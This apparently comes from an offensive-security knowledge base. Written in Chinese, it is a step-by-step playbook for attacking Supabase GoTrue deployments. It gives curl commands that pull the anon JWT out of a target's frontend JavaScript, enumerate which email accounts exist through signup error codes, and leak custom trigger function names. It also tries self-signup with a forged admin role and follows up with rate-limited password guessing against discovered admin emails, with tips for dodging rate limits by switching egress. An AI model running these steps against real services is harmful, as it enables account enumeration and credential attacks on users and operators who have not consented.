# Supabase GoTrue /auth/v1/signup 账号存在性枚举 + 自定义触发器名泄露

## 0) 适用条件
- 目标前端 bundle 内硬编码 Supabase anon JWT（payload 含 `"role":"anon"`、`"ref":"<project_ref>"`）。
- 能直连 `https://<ref>.supabase.co`；本机有代理时一律 `curl --noproxy '*'`（否则常见 000 / TLS EOF）。
- 一个探测用强口令（对已存在邮箱不会生效，仅为满足接口格式）。

## 1) 取 anon JWT 与项目地址（现取，勿抄死值，key 随构建轮换）
```bash
curl -sk --noproxy '*' "https://<FRONTEND_HOST>/login" -o login.html
grep -oE '/_next/static/chunks/[^"]+\.js|/assets/[^"]+\.js' login.html | sort -u
# 对每个 chunk：
curl -sk --noproxy '*' "https://<FRONTEND_HOST><chunk>" \
  | grep -oE 'https://[a-z0-9]+\.supabase\.co|eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9\.[A-Za-z0-9_.-]+' | sort -u
# 判据：JWT 中段 base64url 解码后含 "role":"anon"、"ref":"<project_ref>"
export REF=<project_ref> ANON=<anon_jwt>
# 顺手看开关（零凭据）：
curl -sk --noproxy '*' -H "apikey: $ANON" "https://$REF.supabase.co/auth/v1/settings"
#   → disable_signup / mailer_autoconfirm / external.email 等
```

## 2) 两发判存在性（核心）
```bash
# 2.1 疑似管理员/业务邮箱
curl -sk --noproxy '*' -X POST "https://$REF.supabase.co/auth/v1/signup" \
  -H "apikey: $ANON" -H 'Content-Type: application/json' \
  -d '{"email":"admin@<TARGET_DOMAIN>","password":"Probe!23AaZz"}' -w '\nHTTP=%{http_code}\n'
# 已注册 → HTTP 422
# {"code":422,"error_code":"user_already_exists","msg":"User already registered"}

# 2.2 随机邮箱 + 故意申请 admin 角色（同时观察业务侧自定义校验）
curl -sk --noproxy '*' -X POST "https://$REF.supabase.co/auth/v1/signup" \
  -H "apikey: $ANON" -H 'Content-Type: application/json' \
  -d '{"email":"qa.probe.<unix_ts>@example.com","password":"Probe!23AaZz","data":{"role":"admin","is_admin":true}}' \
  -w '\nHTTP=%{http_code}\n'
# 不存在且域名被业务触发器拒 → HTTP 500
# {"code":"23514","message":"<trigger_fn>: qa.probe.<unix_ts>@example.com",
#  "hint":"reserved test domain or internal domain is not allowed for self-service signup"}
# 23514 = PostgreSQL check_violation；message 冒号前缀即自定义 PL/pgSQL 触发器函数名。
```

## 3) 判据表
| 响应 | 含义 |
|---|---|
| `200` + `identities>=1` | 新邮箱，账号被**真的创建**（有副作用，批量扫描慎用） |
| `422` `error_code=user_already_exists` | 邮箱已注册（直接判存在） |
| `500` `code="23514"` + message 带函数名 | 邮箱不存在，被域名/角色策略触发器拒绝；同时泄露内部函数名 |
| 其它 `400/422` | 该部署另有限制，按 message 分类，不要直接下结论 |

## 4) 后续：把命中的管理员邮箱交给弱口令定向验证
```bash
curl -sk --noproxy '*' -X POST "https://$REF.supabase.co/auth/v1/token?grant_type=password" \
  -H "apikey: $ANON" -H 'Content-Type: application/json' \
  -d '{"email":"admin@<TARGET_DOMAIN>","password":"x"}' -w '\nHTTP=%{http_code}\n'
# 错口令 → 400 {"error_code":"invalid_credentials","msg":"Invalid login credentials"}
# 本轮未出现验证码/锁定提示，可作 ≤50 次/5 分钟的定向口令强度验证；
# 关键：invalid_credentials 对「错口令」与「不存在邮箱」不可区分 → 存在性判定只走 §2 的 422。
```

## 5) 失败时的常见原因
- `401 {"message":"Invalid API key"}` → anon 与 ref 不匹配或已轮换，回前端重取。
- 所有邮箱都 `200 identities>=1` → 该部署对已存在邮箱做掩码（不回 422），改用 identities 掩码判据（见同族条目 `supabase-auth-signup-identities-enum-token-oracle-postgrest`）。
- 所有邮箱都 422/400 → signup 被完全关闭；改走 `/auth/v1/otp` 或 `/auth/v1/token` 通道。
- `429` / `Retry-After` → 有限流，降速或换出口。
- 走代理得 `000` / TLS EOF → 改 `--noproxy '*'` 直连（本类目标第一假阴性来源）。

## 6) 边界（别超卖）
- 只泄露「邮箱是否已注册」与一个自定义触发器函数名；不含口令、user id、手机号等属性。
- 若 `mailer_autoconfirm=true`，随机新邮箱的 signup 会建出可用账号（副作用），批量枚举必须用可控域名并事后清理。
- 与 token 端点的 `email_not_confirmed` 不同：后者是口令正确性 oracle，**不是**存在性 oracle。